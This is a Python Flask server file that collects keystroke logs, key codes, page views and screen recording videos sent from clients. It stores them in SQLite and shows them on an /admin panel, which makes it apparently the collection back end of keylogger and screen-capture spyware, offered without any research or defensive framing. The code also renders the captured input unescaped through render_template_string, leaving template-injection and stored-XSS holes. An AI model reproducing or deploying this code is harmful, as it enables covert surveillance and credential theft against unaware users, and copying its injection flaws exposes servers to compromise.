from flask import Flask, request, jsonify, render_template_string, send_file
import sqlite3
import os
import base64
from datetime import datetime

app = Flask(__name__)
DATABASE = 'security_data.db'

# Initialize the database
def init_db():
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS tracking
                 (id INTEGER PRIMARY KEY, page TEXT, timestamp TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS keylogger
                 (id INTEGER PRIMARY KEY, key TEXT, code TEXT, timestamp TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS screen_recorder
                 (id INTEGER PRIMARY KEY, video BLOB, timestamp TEXT)''')
    conn.commit()
    conn.close()

init_db()

# Endpoint to handle page tracking
@app.route('/track-page-view', methods=['POST'])
def track_page_view():
    data = request.json
    page = data['page']
    timestamp = datetime.now().isoformat()
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute("INSERT INTO tracking (page, timestamp) VALUES (?, ?)", (page, timestamp))
    conn.commit()
    conn.close()
    return jsonify({'status': 'success'})

# Endpoint to handle keylogger data
@app.route('/keylogger', methods=['POST'])
def handle_keylogger():
    data = request.json
    key = data['key']
    code = data['code']
    timestamp = data['timestamp']
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute("INSERT INTO keylogger (key, code, timestamp) VALUES (?, ?, ?)", (key, code, timestamp))
    conn.commit()
    conn.close()
    return jsonify({'status': 'success'})

# Endpoint to handle screen recorder data
@app.route('/screen-recorder', methods=['POST'])
def handle_screen_recorder():
    file = request.files['video']
    video_data = file.read()
    timestamp = datetime.now().isoformat()
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute("INSERT INTO screen_recorder (video, timestamp) VALUES (?, ?)", (video_data, timestamp))
    conn.commit()
    conn.close()
    return jsonify({'status': 'success'})

# Admin interface to view collected data
@app.route('/admin')
def admin():
    conn = sqlite3.connect(DATABASE)
    c = conn.cursor()
    c.execute("SELECT * FROM tracking")
    tracking_data = c.fetchall()
    c.execute("SELECT * FROM keylogger")
    keylogger_data = c.fetchall()
    c.execute("SELECT * FROM screen_recorder")
    screen_recorder_data = c.fetchall()
    conn.close()

    tracking_html = ''.join([f"<tr><td>{row[1]}</td><td>{row[2]}</td></tr>" for row in tracking_data])
    keylogger_html = ''.join([f"<tr><td>{row[1]}</td><td>{row[2]}</td><td>{row[3]}</td></tr>" for row in keylogger_data])
    screen_recorder_html = ''.join([f"<tr><td><video controls><source src='data:video/webm;base64,{base64.b64encode(row[1]).decode('utf-8')}' type='video/webm'></video></td><td>{row[2]}</td></tr>" for row in screen_recorder_data])

    html = f"""
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Admin Panel</title>
        <style>
            body {{ font-family: Arial, sans-serif; }}
            table {{ width: 100%; border-collapse: collapse; }}
            th, td {{ border: 1px solid #ddd; padding: 8px; }}
            th {{ background-color: #f2f2f2; text-align: left; }}
        </style>
    </head>
    <body>
        <h1>Admin Panel</h1>
        <h2>Tracking Data</h2>
        <table>
            <tr><th>Page</th><th>Timestamp</th></tr>
            {tracking_html}
        </table>
        <h2>Keylogger Data</h2>
        <table>
            <tr><th>Key</th><th>Code</th><th>Timestamp</th></tr>
            {keylogger_html}
        </table>
        <h2>Screen Recorder Data</h2>
        <table>
            <tr><th>Video</th><th>Timestamp</th></tr>
            {screen_recorder_html}
        </table>
    </body>
    </html>
    """
    return render_template_string(html)

if __name__ == '__main__':
    app.run(debug=True)
